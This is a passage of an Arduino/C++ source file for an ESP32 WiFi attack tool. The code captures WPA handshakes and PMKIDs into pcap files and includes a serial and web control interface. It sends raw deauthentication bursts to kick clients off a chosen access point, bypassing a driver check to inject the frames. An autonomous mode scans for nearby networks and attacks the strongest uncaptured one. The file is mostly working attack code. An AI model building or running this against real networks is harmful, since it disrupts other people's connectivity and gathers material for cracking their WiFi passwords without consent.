// ESP32-C3 / C6 / S3 / C5: 802.11 handshake/PMKID capture + deauth + LittleFS pcap + web UI
// Standalone: AP only, no home network needed. Serial (USB) control:
//   help | scan | cap <bssid> <ch> [sec] | stop | status | s | ap [1..13] | auto <sec> | auto off | ls | rm <file>
// Build/flash: build.ps1 / flash.ps1 (see README.md). Link flag -Wl,-z,muldefs is required
// for raw tx/deauth on core 3.x, otherwise esp_wifi_80211_tx returns 258.

#include <WiFi.h>
#include <WebServer.h>
#include <LittleFS.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <freertos/FreeRTOS.h>
#include <freertos/queue.h>

// Allow raw deauth frames through the Wi-Fi driver sanity check (weak symbol override).
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

static const char* AP_SSID = "ESP32-HS";
static const char* AP_PASS = "handshake";

WebServer server(80);

struct Frame {
  uint16_t len;
  uint8_t data[600];
};

static QueueHandle_t frameQ = nullptr;

static volatile bool capturing = false;
static volatile bool complete = false;
static volatile bool pendingStart = false;
static volatile uint32_t framesWritten = 0;
static volatile bool haveM1 = false, haveM2 = false, haveM3 = false, haveM4 = false, havePmkid = false;

static uint8_t tBssid[6];
static uint8_t tChannel = 1;
static uint8_t apChannel = 1;
static volatile uint8_t pendingApCh = 0;
static uint32_t capStart = 0;
static uint32_t capDur = 60;
static uint8_t pendingBssid[6];
static uint8_t pendingCh = 1;
static uint32_t pendingDur = 60;

// Autonomous mode: AP/web stay up for a 5 min grace period, then strongest AP first.
static uint16_t autoDur = 60;
static bool autoMode = false;
static bool autoApOff = false;
static uint32_t autoEnableMs = 0;
static uint8_t autoState = 0;
static uint32_t autoNextAt = 0;
static uint8_t autoTriedCount = 0;

static File pcap;
static char curFile[84] = {0};
static bool haveFile = false;
static uint32_t capBudget = 0;
static bool diskFull = false;
static char capErr[16] = {0};

static void setCapErr(const char* s) {
  snprintf(capErr, sizeof(capErr), "%s", s);
}

struct PairState {
  uint8_t sta[6];
  uint8_t m1NonceBuf[32];
  bool used, m1, m1Nonce, m2, m2AfterM1, m2Nonce, m2Mic, m3, m3Nonce;
  uint64_t r1, r2, r3;
  uint32_t seq;
};
static PairState pairs[6];
static uint32_t pairSeq = 0;

static uint8_t clients[6][6];
static volatile int nClients = 0;

static uint32_t lastDeauth = 0;
static volatile esp_err_t lastTxErr = ESP_OK;

static const uint8_t BCAST[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

static bool writePcapHeader(File& f) {
  static const uint8_t h[24] = {
    0xd4, 0xc3, 0xb2, 0xa1, 2, 0, 4, 0, 0, 0, 0, 0,
    0, 0, 0, 0, 0xff, 0xff, 0, 0, 105, 0, 0, 0
  }; // little-endian pcap 2.4, snaplen 65535, DLT_IEEE802_11 (105)
  return f.write(h, sizeof(h)) == sizeof(h);
}

static void writeRecord(const uint8_t* d, uint16_t len) {
  if (!pcap || diskFull) return;
  uint32_t need = 16u + len;
  if (need > capBudget) {
    diskFull = true;
    return;
  }
  uint32_t ms = millis();
  uint32_t sec = ms / 1000;
  uint32_t usec = (ms % 1000) * 1000;
  uint32_t l = len;
  pcap.write((const uint8_t*)&sec, 4);
  pcap.write((const uint8_t*)&usec, 4);
  pcap.write((const uint8_t*)&l, 4);
  pcap.write((const uint8_t*)&l, 4);
  pcap.write(d, len);
  capBudget -= need;
  framesWritten++;
}

static inline bool macEq(const uint8_t* a, const uint8_t* b) {
  return memcmp(a, b, 6) == 0;
}

static inline bool enqueue(const uint8_t* d, uint16_t len) {
  if (!frameQ) return false;
  Frame f;
  if (len > sizeof(f.data)) len = sizeof(f.data);
  f.len = len;
  memcpy(f.data, d, len);
  return xQueueSend(frameQ, &f, 0) == pdTRUE;
}

static void learnClient(const uint8_t* f) {
  bool tods = f[1] & 0x01;
  bool fromds = f[1] & 0x02;
  const uint8_t* sta = nullptr;
  if (tods && !fromds) {
    if (!macEq(f + 4, tBssid)) return;
    sta = f + 10;
  } else if (!tods && fromds) {
    if (!macEq(f + 10, tBssid)) return;
    sta = f + 4;
  }
  if (!sta) return;
  if (sta[0] & 0x01) return;
  int n = nClients;
  for (int i = 0; i < n; i++)
    if (macEq(clients[i], sta)) return;
  if (n < 6) {
    memcpy(clients[n], sta, 6);
    nClients = n + 1;
  }
}

static bool nonZero(const uint8_t* p, int n) {
  for (int i = 0; i < n; i++)
    if (p[i]) return true;
  return false;
}

static void checkPmkid(const uint8_t* k, int eapolLen) {
  if (eapolLen < 97) return;
  uint16_t kdLen = (k[93] << 8) | k[94];
  if (95 + kdLen > eapolLen) return;
  const uint8_t* p = k + 95;
  const uint8_t* e = p + kdLen;
  while (p + 2 <= e) {
    uint8_t eid = p[0];
    uint8_t elen = p[1];
    if (p + 2 + elen > e) break;
    if (eid == 0xDD && elen == 20 &&
        p[2] == 0x00 && p[3] == 0x0F && p[4] == 0xAC && p[5] == 0x04 &&
        nonZero(p + 6, 16)) {
      havePmkid = true;
      return;
    }
    if (elen == 0) break;
    p += 2 + elen;
  }
}

static struct PairState* pairFor(const uint8_t* sta) {
  int freeIdx = -1, oldIdx = 0;
  uint32_t oldest = UINT32_MAX;
  for (int i = 0; i < 6; i++) {
    if (pairs[i].used && macEq(pairs[i].sta, sta)) {
      pairs[i].seq = ++pairSeq;
      return &pairs[i];
    }
    if (!pairs[i].used && freeIdx < 0) freeIdx = i;
    if (pairs[i].used && pairs[i].seq < oldest) {
      oldest = pairs[i].seq;
      oldIdx = i;
    }
  }
  // Recycle the least recently seen STA instead of dropping handshakes when >6 clients appear.
  PairState* p = &pairs[freeIdx >= 0 ? freeIdx : oldIdx];
  memset(p, 0, sizeof(*p));
  p->used = true;
  p->seq = ++pairSeq;
  memcpy(p->sta, sta, 6);
  return p;
}

static void parseEapol(const uint8_t* f, int len, int off) {
  if (!capturing) return;
  if (off + 4 > len) return;
  const uint8_t* e = f + off;
  if (e[1] != 3) return;
  int eapolLen = (e[2] << 8) | e[3];
  if (off + 4 + eapolLen > len) return;
  if (eapolLen < 95) return;
  const uint8_t* k = e + 4;
  uint16_t ki = (k[1] << 8) | k[2];
  if (!(ki & 0x0008)) return; // pairwise key only; ignore group-key handshake
  bool ack = ki & 0x0080;
  bool mic = ki & 0x0100;
  bool secure = ki & 0x0200;
  if (!ack && !mic) return;

  uint64_t replay = 0;
  for (int i = 5; i < 13; i++) replay = (replay << 8) | k[i];
  bool nonceOk = nonZero(k + 13, 32);
  bool micOk = nonZero(k + 77, 16);

  const uint8_t* sta;
  if (ack) {
    if (!macEq(f + 10, tBssid)) return;
    sta = f + 4;
  } else {
    if (!macEq(f + 4, tBssid)) return;
    sta = f + 10;
  }
  if (sta[0] & 0x01) return;

  if (ack && !mic) {
    haveM1 = true;
    checkPmkid(k, eapolLen);
  } else if (!ack && mic && !secure) {
    haveM2 = true;
  } else if (ack && mic && secure) {
    haveM3 = true;
  } else if (!ack && mic && secure) {
    haveM4 = true;
  }

  PairState* p = nullptr;
  if (ack && !mic) {
    p = pairFor(sta);
    if (p) {
      // an M2 saved before this M1 (or from another ANonce) cannot pair with it
      if (!p->m1 || !p->m1Nonce || memcmp(p->m1NonceBuf, k + 13, 32) != 0)
        p->m2AfterM1 = false;
      memcpy(p->m1NonceBuf, k + 13, 32);
      p->m1 = true;
      p->m1Nonce = nonceOk;
      p->r1 = replay;
    }
  } else if (!ack && mic && !secure) {
    p = pairFor(sta);
    if (p) {
      p->m2 = true;
      p->m2Nonce = nonceOk;
      p->m2Mic = micOk;
      p->r2 = replay;
      p->m2AfterM1 = p->m1;
    }
  } else if (ack && mic && secure) {
    p = pairFor(sta);
    if (p) { p->m3 = true; p->m3Nonce = nonceOk; p->r3 = replay; }
  }
  if (p) {
    if (p->m1 && p->m1Nonce && p->m2 && p->m2AfterM1 && p->m2Nonce && p->m2Mic && p->r1 == p->r2)
      complete = true;
    if (p->m2 && p->m2Nonce && p->m2Mic && p->m3 && p->m3Nonce && p->r3 == p->r2 + 1)
      complete = true;
  }
  if (havePmkid) complete = true;
}

static inline int dataHdrLen(const uint8_t* f, uint8_t subtype) {
  int hl = 24;
  if (subtype & 0x8) hl += 2 + ((f[1] & 0x80) ? 4 : 0); // QoS + optional HT control
  return hl;
}

static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!capturing) return;
  const wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 28) return;
  len -= 4; // FCS
  const uint8_t* f = pkt->payload;
  uint8_t ftype = (f[0] >> 2) & 3;
  uint8_t subtype = (f[0] >> 4) & 0xF;

  if (ftype == 0) {
    if ((subtype == 8 || subtype == 5) && macEq(f + 16, tBssid))
      enqueue(f, len);
    return;
  }
  if (ftype != 2) return;
  if (!macEq(f + 4, tBssid) && !macEq(f + 10, tBssid) && !macEq(f + 16, tBssid)) return;

  learnClient(f);

  int hl = dataHdrLen(f, subtype);
  if (len < hl + 8) return;
  if (memcmp(f + hl, "\xAA\xAA\x03\x00\x00\x00\x88\x8E", 8) != 0) return;
  // Only parse frames that made it into the pcap queue, so a dropped EAPOL frame
  // cannot mark the handshake complete while missing from the file.
  if (enqueue(f, len)) parseEapol(f, len, hl + 8);
}

static esp_err_t rawTx(const uint8_t* f, int len) {
  // Auto mode turns softAP off, so the STA interface is the only one left for raw tx.
  wifi_interface_t ifx = (WiFi.getMode() & WIFI_MODE_AP) ? WIFI_IF_AP : WIFI_IF_STA;
  return esp_wifi_80211_tx(ifx, f, len, false);
}

static void sendDeauth(const uint8_t* sta) {
  uint8_t f[26] = {0xC0, 0x00, 0x00, 0x00};
  memcpy(f + 4, sta, 6);
  memcpy(f + 10, tBssid, 6);
  memcpy(f + 16, tBssid, 6);
  f[24] = 0x07;
  f[25] = 0x00;
  lastTxErr = rawTx(f, sizeof(f));
}

static void deauthBurst() {
  sendDeauth(BCAST);
  sendDeauth(BCAST);
  int n = nClients;
  for (int i = 0; i < n; i++) {
    sendDeauth(clients[i]);
    sendDeauth(clients[i]);
  }
}

static const uint8_t SCAN_CACHE = 24;
static uint8_t scBssid[SCAN_CACHE][6];
static char scSsid[SCAN_CACHE][33];
static uint8_t scCount = 0;

static void cacheScan(int n) {
  scCount = 0;
  for (int i = 0; i < n && scCount < SCAN_CACHE; i++) {
    String s = WiFi.SSID(i);
    strncpy(scSsid[scCount], s.c_str(), 32);
    scSsid[scCount][32] = 0;
    memcpy(scBssid[scCount], WiFi.BSSID(i), 6);
    scCount++;
  }
}

static const char* ssidFor(const uint8_t* bssid) {
  for (uint8_t i = 0; i < scCount; i++)
    if (memcmp(scBssid[i], bssid, 6) == 0) return scSsid[i];
  return "";
}

static const char* const RU_UP[32] = {
  "A", "B", "V", "G", "D", "E", "Zh", "Z", "I", "Y", "K", "L", "M", "N", "O", "P",
  "R", "S", "T", "U", "F", "Kh", "Ts", "Ch", "Sh", "Shch", "", "Y", "", "E", "Yu", "Ya"
};
static const char* const RU_LO[32] = {
  "a", "b", "v", "g", "d", "e", "zh", "z", "i", "y", "k", "l", "m", "n", "o", "p",
  "r", "s", "t", "u", "f", "kh", "ts", "ch", "sh", "shch", "", "y", "", "e", "yu", "ya"
};

static const char* translitCp(uint32_t cp) {
  if (cp >= 0x410 && cp <= 0x42F) return RU_UP[cp - 0x410];
  if (cp >= 0x430 && cp <= 0x44F) return RU_LO[cp - 0x430];
  switch (cp) {
    case 0x401: return "Yo";
    case 0x451: return "yo";
    case 0x404: return "Ye";
    case 0x454: return "ye";
    case 0x406: return "I";
    case 0x456: return "i";
    case 0x407: return "Yi";
    case 0x457: return "yi";
    case 0x40E: return "U";
    case 0x45E: return "u";
    case 0x490: return "G";
    case 0x491: return "g";
  }
  return nullptr;
}

static bool nextCp(const uint8_t*& p, uint32_t& cp) {
  uint8_t c = *p;
  if (c < 0x80) {
    cp = c;
    p++;
    return true;
  }
  int extra = 0;
  if ((c & 0xE0) == 0xC0) { cp = c & 0x1F; extra = 1; }
  else if ((c & 0xF0) == 0xE0) { cp = c & 0x0F; extra = 2; }
  else if ((c & 0xF8) == 0xF0) { cp = c & 0x07; extra = 3; }
  else { p++; cp = 0xFFFD; return false; }
  for (int k = 1; k <= extra; k++) {
    if ((p[k] & 0xC0) != 0x80) { p++; cp = 0xFFFD; return false; }
    cp = (cp << 6) | (p[k] & 0x3F);
  }
  p += extra + 1;
  return true;
}

static void buildTag(const char* ss, char* tag, size_t maxLen) {
  size_t len = 0;
  const uint8_t* p = (const uint8_t*)ss;
  while (*p) {
    uint32_t cp = 0;
    bool ok = nextCp(p, cp);
    if (!ok) {
      if (len < maxLen) tag[len++] = '_';
    } else if (cp < 0x80) {
      bool safe = (cp >= 'a' && cp <= 'z') || (cp >= 'A' && cp <= 'Z') ||
                  (cp >= '0' && cp <= '9') || cp == '-' || cp == '_' || cp == '.';
      if (len < maxLen) tag[len++] = safe ? (char)cp : '_';
    } else {
      const char* t = translitCp(cp);
      if (!t) {
        if (len < maxLen) tag[len++] = '_';
      } else {
        for (; *t; t++) if (len < maxLen) tag[len++] = *t;
      }
    }
  }
  while (len && (tag[len - 1] == '_' || tag[len - 1] == '.')) len--;
  tag[len] = 0;
  if (!len) snprintf(tag, maxLen + 1, "%s", "hidden");
}

static void translitText(const char* ss, char* out, size_t maxLen) {
  size_t len = 0;
  const uint8_t* p = (const uint8_t*)ss;
  while (*p) {
    uint32_t cp = 0;
    bool ok = nextCp(p, cp);
    if (!ok) {
      if (len < maxLen) out[len++] = '_';
    } else if (cp < 0x80) {
      if (len < maxLen) out[len++] = (cp >= 0x20 && cp != 0x7F) ? (char)cp : '_';
    } else {
      const char* t = translitCp(cp);
      if (!t) {
        if (len < maxLen) out[len++] = '_';
      } else {
        for (; *t; t++) if (len < maxLen) out[len++] = *t;
      }
    }
  }
  while (len && out[len - 1] == ' ') len--;
  out[len] = 0;
}

static uint32_t nextAttempt(const char* tag) {
  char prefix[32];
  snprintf(prefix, sizeof(prefix), "hs_%s(", tag);
  size_t plen = strlen(prefix);
  uint32_t maxN = 0;
  File root = LittleFS.open("/");
  if (!root) return 1;
  File f = root.openNextFile();
  while (f) {
    if (!f.isDirectory()) {
      const char* n = f.name();
      if (n[0] == '/') n++;
      if (strncmp(n, prefix, plen) == 0) {
        const char* q = n + plen;
        uint32_t v = 0;
        int digits = 0;
        while (*q >= '0' && *q <= '9' && digits < 9) {
          v = v * 10 + (uint32_t)(*q - '0');
          q++;
          digits++;
        }
        if (digits && *q == ')' && v > maxN) maxN = v;
      }
    }
    f = root.openNextFile();
  }
  return maxN + 1;
}

static bool moveAp(uint8_t ch) {
  if (ch < 1 || ch > 13) return false;
  uint8_t actual = 0;
  wifi_second_chan_t second = WIFI_SECOND_CHAN_NONE;
  esp_err_t setErr = ESP_OK;
  esp_err_t getErr = esp_wifi_get_channel(&actual, &second);
  if (getErr != ESP_OK || actual != ch) {
    esp_wifi_deauth_sta(0); // connected AP clients block channel switching
    delay(60);
    for (int i = 0; i < 5; i++) {
      setErr = esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      getErr = esp_wifi_get_channel(&actual, &second);
      if (setErr == ESP_OK && getErr == ESP_OK && actual == ch) break;
      delay(80);
    }
  }
  if (setErr != ESP_OK || getErr != ESP_OK || actual != ch) {
    Serial.printf("[ap] channel %u failed seterr=%d geterr=%d actual=%u\n", ch, (int)setErr, (int)getErr, actual);
    return false;
  }
  apChannel = ch;
  Serial.printf("[ap] channel %u\n", ch);
  return true;
}

static bool startCapture(const uint8_t* bssid, uint8_t ch, uint32_t dur) {
  if (capturing) return false;
  if (!frameQ) {
    setCapErr("queue");
    Serial.println("[cap] frame queue missing");
    return false;
  }
  haveFile = false;
  diskFull = false;
  capErr[0] = 0;
  if (!LittleFS.begin(true)) {
    setCapErr("storage");
    Serial.println("[cap] LittleFS mount failed");
    return false;
  }
  size_t freeB = LittleFS.totalBytes() - LittleFS.usedBytes();
  if (freeB < 16384) {
    setCapErr("storage");
    Serial.println("[cap] storage full");
    return false;
  }

  Frame stale;
  while (xQueueReceive(frameQ, &stale, 0) == pdTRUE) {}

  char tag[28];
  buildTag(ssidFor(bssid), tag, 24);
  uint32_t attempt = nextAttempt(tag);

  uint32_t stamp = millis();
  for (int i = 0; i < 100; i++, stamp++) {
    snprintf(curFile, sizeof(curFile), "/hs_%s(%lu)_%02x%02x%02x%02x%02x%02x_%lu.pcap.part", tag,
             (unsigned long)attempt,
             bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5],
             (unsigned long)stamp);
    if (!LittleFS.exists(curFile)) break;
  }
  if (LittleFS.exists(curFile)) {
    curFile[0] = 0;
    setCapErr("open");
    Serial.println("[cap] open failed: name busy");
    return false;
  }

  uint8_t actualCh = 0;
  wifi_second_chan_t actualSecond = WIFI_SECOND_CHAN_NONE;
  esp_err_t chErr = esp_wifi_get_channel(&actualCh, &actualSecond);
  esp_err_t getErr = chErr;
  if (chErr != ESP_OK || actualCh != ch) {
    // softAP clients block channel switching; drop them so the AP can move
    if (WiFi.getMode() & WIFI_MODE_AP) esp_wifi_deauth_sta(0);
    delay(60);
    for (int i = 0; i < 5; i++) {
      chErr = esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      getErr = esp_wifi_get_channel(&actualCh, &actualSecond);
      if (chErr == ESP_OK && getErr == ESP_OK && actualCh == ch) break;
      delay(80);
    }
  }
  if (chErr != ESP_OK || getErr != ESP_OK || actualCh != ch) {
    Serial.printf("[cap] channel %u failed seterr=%d geterr=%d actual=%u\n",
                  ch, (int)chErr, (int)getErr, actualCh);
    esp_wifi_set_channel(apChannel, WIFI_SECOND_CHAN_NONE);
    curFile[0] = 0;
    setCapErr("channel");
    return false;
  }

  pcap = LittleFS.open(curFile, "w");
  if (!pcap) {
    esp_wifi_set_channel(apChannel, WIFI_SECOND_CHAN_NONE);
    curFile[0] = 0;
    setCapErr("open");
    Serial.println("[cap] open failed");
    return false;
  }
  capBudget = (uint32_t)freeB - 8192;
  if (!writePcapHeader(pcap)) {
    pcap.close();
    LittleFS.remove(curFile);
    esp_wifi_set_channel(apChannel, WIFI_SECOND_CHAN_NONE);
    curFile[0] = 0;
    setCapErr("write");
    Serial.println("[cap] write failed");
    return false;
  }
  pcap.flush(); // header must survive a reset before stopCapture

  memcpy(tBssid, bssid, 6);
  tChannel = ch;
  capDur = dur;
  haveM1 = haveM2 = haveM3 = haveM4 = havePmkid = false;
  complete = false;
  framesWritten = 0;
  nClients = 0;
  memset(pairs, 0, sizeof(pairs));
  lastTxErr = ESP_OK;

  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_promiscuous(true);

  capStart = millis();
  lastDeauth = millis() - 2500; // first deauth burst right away
  capturing = true;
  Serial.printf("[cap] start %s ch%u actual=%u seterr=%d %lus\n", curFile, ch, actualCh, (int)chErr, (unsigned long)dur);
  return true;
}

static void stopCapture() {
  if (!capturing) return;
  capturing = false;
  esp_wifi_set_promiscuous(false);

  Frame f;
  while (xQueueReceive(frameQ, &f, 0) == pdTRUE) writeRecord(f.data, f.len);

  if (pcap) {
    pcap.flush();
    pcap.close();
  }
  if (diskFull)
    Serial.println("[cap] disk full, stopped early");

  size_t sz = 0;
  File chk = LittleFS.open(curFile, "r");
  if (chk) {
    sz = chk.size();
    chk.close();
  }
  if (sz <= 24) {
    LittleFS.remove(curFile);
    haveFile = false;
    Serial.println("[cap] empty, removed");
  } else {
    bool ok = complete; // valid M1+M2, M2+M3 or PMKID; timeout/manual stop without it is unusable
    // .part is dropped only now, when power is still on: a leftover .part means interrupted capture
    String fin = curFile;
    if (fin.endsWith(".part")) fin.remove(fin.length() - 5);
    if (!ok) fin = fin.substring(0, fin.length() - 5) + "_nowork.pcap";
    if (LittleFS.rename(curFile, fin))
      snprintf(curFile, sizeof(curFile), "%s", fin.c_str());
    else
      Serial.println("[cap] finalize rename failed");
    haveFile = true;
    Serial.printf("[cap] done %s %u bytes frames=%lu m1=%d m2=%d m3=%d m4=%d pmkid=%d tx=%d ok=%d\n",
                  curFile, (unsigned)sz, (unsigned long)framesWritten,
                  (int)haveM1, (int)haveM2, (int)haveM3, (int)haveM4,
                  (int)havePmkid, (int)lastTxErr, (int)ok);
  }

  esp_wifi_set_channel(apChannel, WIFI_SECOND_CHAN_NONE);
}

static bool parseMac(const char* s, uint8_t* out) {
  unsigned v[6];
  int end = -1;
  if (sscanf(s, "%x:%x:%x:%x:%x:%x%n", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5], &end) != 6)
    return false;
  if (end < 0 || s[end] != 0) return false;
  for (int i = 0; i < 6; i++) {
    if (v[i] > 0xFF) return false;
    out[i] = (uint8_t)v[i];
  }
  return true;
}

static bool validBssid(const uint8_t* m) {
  if (m[0] & 0x01) return false;
  for (int i = 0; i < 6; i++)
    if (m[i]) return true;
  return false;
}

// ---- Autonomous mode (Pwnagotchi-like): scan, attack strongest AP, bounded by autoDur ----
static const uint32_t AUTO_AP_GRACE_MS = 5UL * 60UL * 1000UL;
static const uint8_t AUTO_DUR_MIN = 10;
static const uint16_t AUTO_DUR_MAX = 600;
static const uint8_t AUTO_CAND_MAX = 32;
static const uint8_t AUTO_TRIED_MAX = 32;

struct AutoCand {
  uint8_t bssid[6];
  uint8_t ch;
  int16_t rssi;
  char ssid[33];
};
static AutoCand autoCands[AUTO_CAND_MAX];
static uint8_t autoTried[AUTO_TRIED_MAX][6];

static bool autoIsTried(const uint8_t* b) {
  for (uint8_t i = 0; i < autoTriedCount; i++)
    if (memcmp(autoTried[i], b, 6) == 0) return true;
  return false;
}

static void autoMarkTried(const uint8_t* b) {
  // Keep the last 32 tried APs instead of dropping the whole list on overflow.
  if (autoTriedCount >= AUTO_TRIED_MAX) {
    memmove(autoTried[0], autoTried[1], 6 * (AUTO_TRIED_MAX - 1));
    memcpy(autoTried[AUTO_TRIED_MAX - 1], b, 6);
    return;
  }
  memcpy(autoTried[autoTriedCount++], b, 6);
}

// Skip APs that already have a valid pcap (no _nowork suffix) in LittleFS.
static bool hasGoodPcap(const uint8_t* bssid) {
  char pat[16];
  snprintf(pat, sizeof(pat), "_%02x%02x%02x%02x%02x%02x_",
           bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5]);
  File root = LittleFS.open("/");
  if (!root) return false;
  bool found = false;
  File f = root.openNextFile();
  while (f) {
    if (!f.isDirectory()) {
      String n = f.name();
      if (n.endsWith(".pcap") && !n.endsWith("_nowork.pcap") && n.indexOf(pat) >= 0) {
        found = true;
        break;
      }
    }
    f = root.openNextFile();
  }
  root.close();
  return found;
}

static void rememberNet(const uint8_t* bssid, const char* ssid) {
  for (uint8_t i = 0; i < scCount; i++) {
    if (memcmp(scBssid[i], bssid, 6) == 0) {
      strncpy(scSsid[i], ssid, 32);
      scSsid[i][32] = 0;
      return;
    }
  }
  if (scCount >= SCAN_CACHE) return; // keep scan cache intact; name falls back to hidden
  uint8_t slot = scCount++;
  memcpy(scBssid[slot], bssid, 6);
  strncpy(scSsid[slot], ssid, 32);
  scSsid[slot][32] = 0;
}

static uint32_t autoLeftSec() {
  if (!autoMode || autoApOff) return 0;
  uint32_t elapsed = (millis() - autoEnableMs) / 1000;
  uint32_t total = AUTO_AP_GRACE_MS / 1000;
  return elapsed >= total ? 0 : total - elapsed;
}

static void autoDropNoWork() {
  if (haveFile && curFile[0] && strstr(curFile, "_nowork.pcap")) {
    LittleFS.remove(curFile);
    Serial.printf("[auto] nowork deleted %s\n", curFile);
    haveFile = false;
    curFile[0] = 0;
  }
}

static void autoEnable(uint16_t dur) {
  if (dur < AUTO_DUR_MIN) dur = AUTO_DUR_MIN;
  if (dur > AUTO_DUR_MAX) dur = AUTO_DUR_MAX;
  autoDur = dur;
  if (!autoMode) {
    if (capturing) {
      stopCapture();
      autoDropNoWork();
    }
    pendingStart = false;
    autoMode = true;
    autoApOff = false;
    autoEnableMs = millis();
    autoState = 0;
    autoTriedCount = 0;
    autoNextAt = millis();
    Serial.printf("[auto] enabled dur=%us, starts now; AP+web off in %lus (auto off to cancel)\n",
                  (unsigned)autoDur, (unsigned long)(AUTO_AP_GRACE_MS / 1000));
  } else {
    Serial.printf("[auto] dur=%us left=%lus\n", (unsigned)autoDur, (unsigned long)autoLeftSec());
  }
}

static void autoDisable() {
  if (!autoMode) return;
  if (capturing) {
    stopCapture();
    autoDropNoWork();
  }
  bool wasActive = autoApOff;
  autoMode = false;
  autoApOff = false;
  autoState = 0;
  autoTriedCount = 0;
  if (wasActive) {
    WiFi.mode(WIFI_AP_STA);
    WiFi.setSleep(false);
    WiFi.softAP(AP_SSID, AP_PASS, apChannel, 0, 4);
    esp_wifi_set_channel(apChannel, WIFI_SECOND_CHAN_NONE);
    Serial.printf("[auto] off, AP restored ch=%u\n", apChannel);
  } else {
    Serial.println("[auto] off");
  }
}

static void autoEnterActive() {
  if (capturing) {
    stopCapture();
    autoDropNoWork();
  }
  pendingStart = false;
  pendingApCh = 0;
  autoApOff = true;
  autoState = 0;
  autoTriedCount = 0;
  autoNextAt = millis();
  autoDropNoWork();
  esp_wifi_set_promiscuous(false);
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  WiFi.setSleep(false);
  Serial.printf("[auto] AP off, scanning (attack %us/AP)\n", (unsigned)autoDur);
}

static void autoScanAndStart() {
  int n = WiFi.scanNetworks(false, true, false, 200);
  if (n <= 0) {
    // empty/failed scan happens now and then (driver still busy, transient RF): retry once
    WiFi.scanDelete();
    delay(250);
    n = WiFi.scanNetworks(false, true, false, 200);
  }
  if (n < 0) {
    Serial.printf("[auto] scan failed %d\n", n);
    autoNextAt = millis() + 3000;
    return;
  }
  cacheScan(n);
  int count = 0;
  for (int i = 0; i < n && count < AUTO_CAND_MAX; i++) {
    const uint8_t* b = WiFi.BSSID(i);
    int ch = WiFi.channel(i);
    if (!b || !validBssid(b) || ch < 1 || ch > 13) continue;
    if (autoIsTried(b) || hasGoodPcap(b)) continue;
    AutoCand& c = autoCands[count++];
    memcpy(c.bssid, b, 6);
    c.ch = (uint8_t)ch;
    c.rssi = (int16_t)WiFi.RSSI(i);
    String ss = WiFi.SSID(i);
    strncpy(c.ssid, ss.c_str(), 32);
    c.ssid[32] = 0;
  }
  WiFi.scanDelete();
  if (!count) {
    if (n == 0) {
      // empty scan: retry soon, keep the tried list so we do not re-attack the same APs
      Serial.println("[auto] scan empty, retry");
      autoNextAt = millis() + 2000;
      return;
    }
    if (autoTriedCount) Serial.printf("[auto] round done (%d APs), rescan\n", n);
    autoTriedCount = 0;
    autoNextAt = millis() + 2000;
    return;
  }
  int best = 0;
  for (int i = 1; i < count; i++)
    if (autoCands[i].rssi > autoCands[best].rssi) best = i;
  AutoCand& c = autoCands[best];
  autoMarkTried(c.bssid);
  rememberNet(c.bssid, c.ssid);
  char ss[33];
  translitText(c.ssid, ss, 32);
  Serial.printf("[auto] target %02x:%02x:%02x:%02x:%02x:%02x ch%u rssi=%d %s\n",
                c.bssid[0], c.bssid[1], c.bssid[2], c.bssid[3], c.bssid[4], c.bssid[5],
                (unsigned)c.ch, (int)c.rssi, ss[0] ? ss : "<hidden>");
  if (!startCapture(c.bssid, c.ch, autoDur)) {
    Serial.printf("[auto] start failed err=%s\n", capErr);
    if (!strcmp(capErr, "storage")) {
      Serial.println("[auto] storage full, stopping auto");
      autoDisable();
    } else {
      autoNextAt = millis() + 500;
    }
    return;
  }
  autoState = 1;
}

static void autoStep() {
  if (!autoMode) return;
  // Grace phase: auto runs immediately with AP/web still up; after 5 min AP goes off.
  if (!autoApOff && (uint32_t)(millis() - autoEnableMs) >= AUTO_AP_GRACE_MS && !capturing) {
    autoEnterActive();
    return;
  }
  if (capturing) return;
  if (autoState == 1) {
    autoState = 0;
    if (complete && haveFile) {
      Serial.printf("[auto] handshake saved %s\n", curFile);
    } else {
      autoDropNoWork();
      if (!haveFile) Serial.println("[auto] attack failed, nothing saved");
    }
    autoNextAt = millis() + 200;
    return;
  }
  if ((int32_t)(millis() - autoNextAt) < 0) return;
  autoScanAndStart();
}

// Active capture file is not listed until finalised: its on-flash size is stale while open.
static bool isActiveFile(const String& n) {
  if (!capturing || !curFile[0]) return false;
  return n == curFile || n == (curFile + 1);
}

static String jsonEsc(const String& s) {
  String o;
  for (size_t i = 0; i < s.length(); i++) {
    char c = s[i];
    if (c == '"' || c == '\\') {
      o += '\\';
      o += c;
    } else if ((uint8_t)c < 0x20) {
      o += '?';
    } else {
      o += c;
    }
  }
  return o;
}

#include "page.h"

static void sendText(int code, const char* type, const String& body) {
  server.sendHeader("Cache-Control", "no-store");
  server.send(code, type, body);
}

static void handleRoot() {
  server.sendHeader("Cache-Control", "no-store");
  server.send_P(200, "text/html; charset=utf-8", PAGE);
}

static void handleScan() {
  if (capturing || pendingStart || autoMode) {
    sendText(409, "application/json", "{\"err\":\"busy\"}");
    return;
  }
  int n = WiFi.scanNetworks(false, true, false, 200);
  if (n <= 0) {
    WiFi.scanDelete();
    delay(250);
    n = WiFi.scanNetworks(false, true, false, 200);
  }
  if (n < 0) n = 0;
  String j = "[";
  bool first = true;
  for (int i = 0; i < n; i++) {
    if (!first) j += ",";
    first = false;
    char ss[33];
    translitText(WiFi.SSID(i).c_str(), ss, 32);
    j += "{\"s\":\"" + jsonEsc(ss) + "\",\"b\":\"" + WiFi.BSSIDstr(i) + "\",\"c\":" +
